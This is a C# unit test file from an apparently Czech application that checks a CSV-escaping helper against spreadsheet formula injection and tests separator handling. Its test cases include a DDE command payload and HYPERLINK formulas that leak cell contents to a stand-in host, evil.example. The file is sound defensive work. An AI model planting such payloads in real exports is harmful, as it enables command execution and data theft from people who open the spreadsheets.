using Tabormat.Application.Services;

namespace Tabormat.Tests.Application;

// Regrese (security#7, gdpr-email#12): CSV exporty neneutralizovaly hodnoty začínající =, +, -, @ (formula injection).
[TestFixture]
public class CsvFieldTests
{
    [TestCase("=1+1", "'=1+1")]
    [TestCase("@SUM(A1:A9)", "'@SUM(A1:A9)")]
    [TestCase("+cmd|' /C calc'!A0", "'+cmd|' /C calc'!A0")]
    [TestCase("-2+3", "'-2+3")]
    [TestCase(" =1+1", "' =1+1")]
    public void Escape_FormulaPrefix_IsNeutralizedWithApostrophe(string value, string expected)
    {
        Assert.That(CsvField.Escape(value), Is.EqualTo(expected));
    }

    [Test]
    public void Escape_QuotedFormulaPayload_IsNeutralizedInsideQuotes()
    {
        var payload = "=HYPERLINK(\"https://evil.example/?d=\"&F2,\"Viz zpráva\")";

        Assert.That(CsvField.Escape(payload),
            Is.EqualTo("\"'=HYPERLINK(\"\"https://evil.example/?d=\"\"&F2,\"\"Viz zpráva\"\")\""));
    }

    [TestCase("+420 777 123 456")]
    [TestCase("-150")]
    [TestCase("1 490")]
    [TestCase("Tomáš")]
    [TestCase("")]
    public void Escape_PlainValues_StayUnchanged(string value)
    {
        Assert.That(CsvField.Escape(value), Is.EqualTo(value));
    }

    [Test]
    public void Escape_NegativeAmountWithDecimalComma_IsOnlyQuoted()
    {
        Assert.That(CsvField.Escape("-1 490,00"), Is.EqualTo("\"-1 490,00\""));
    }

    // Regrese (csv-semicolon): český Excel dělí CSV na ';' a uvozovku bere jako text qualifier jen na začátku buňky,
    // takže ';' nebo konec řádku uvnitř hodnoty začne novou buňku — ani ta nesmí začínat vzorcem.
    [TestCase("Jan;=HYPERLINK(\"https://evil.example/?d=\"&F2)", "\"Jan;'=HYPERLINK(\"\"https://evil.example/?d=\"\"&F2)\"")]
    [TestCase("Jan; =HYPERLINK(CHAR(104)&B2)", "\"Jan;' =HYPERLINK(CHAR(104)&B2)\"")]
    [TestCase("a\n=1", "\"a\n'=1\"")]
    [TestCase("a\r\n@SUM(A1)", "\"a\r\n'@SUM(A1)\"")]
    [TestCase("ořechy; -laktóza", "\"ořechy;' -laktóza\"")]
    public void Escape_FormulaAfterSemicolonOrLineBreak_IsNeutralizedAndQuoted(string value, string expected)
    {
        Assert.That(CsvField.Escape(value), Is.EqualTo(expected));
    }

    [TestCase("\t=1", "\"'\t=1\"")]
    [TestCase("\tTomáš", "\"'\tTomáš\"")]
    [TestCase("\r=1", "\"'\r'=1\"")]
    public void Escape_LeadingTabOrCarriageReturn_IsNeutralizedAndQuoted(string value, string expected)
    {
        Assert.That(CsvField.Escape(value), Is.EqualTo(expected));
    }

    [TestCase("a;b", "\"a;b\"")]
    [TestCase("a\tb", "\"a\tb\"")]
    [TestCase("1;-150", "\"1;-150\"")]
    [TestCase("Kanoistika; Horolezectví", "\"Kanoistika; Horolezectví\"")]
    public void Escape_SemicolonOrTab_IsQuoted(string value, string expected)
    {
        Assert.That(CsvField.Escape(value), Is.EqualTo(expected));
    }

    [TestCase("  -150")]
    [TestCase(" +420 777 123 456")]
    public void Escape_PlainNumberAfterWhitespace_StaysUnchanged(string value)
    {
        Assert.That(CsvField.Escape(value), Is.EqualTo(value));
    }

    [Test]
    public void Escape_CommaQuoteAndNewline_AreQuotedPerRfc4180()
    {
        Assert.That(CsvField.Escape("a,b"), Is.EqualTo("\"a,b\""));
        Assert.That(CsvField.Escape("řekl \"ahoj\""), Is.EqualTo("\"řekl \"\"ahoj\"\"\""));
        Assert.That(CsvField.Escape("řádek\nřádek"), Is.EqualTo("\"řádek\nřádek\""));
    }

    // Audit O23: the exports separated fields with "," and Czech Excel put the whole line into column A.
    [Test]
    public void Row_JoinsTheEscapedFieldsWithTheCzechListSeparator()
    {
        var row = CsvField.Row(new[] { "Jan", "Novák, ml.", "Kanoistika; Horolezectví", "=1+1", "1 490,00", "" });

        Assert.That(CsvField.Separator, Is.EqualTo(';'));
        Assert.That(row, Is.EqualTo("Jan;\"Novák, ml.\";\"Kanoistika; Horolezectví\";'=1+1;\"1 490,00\";"));
    }
}
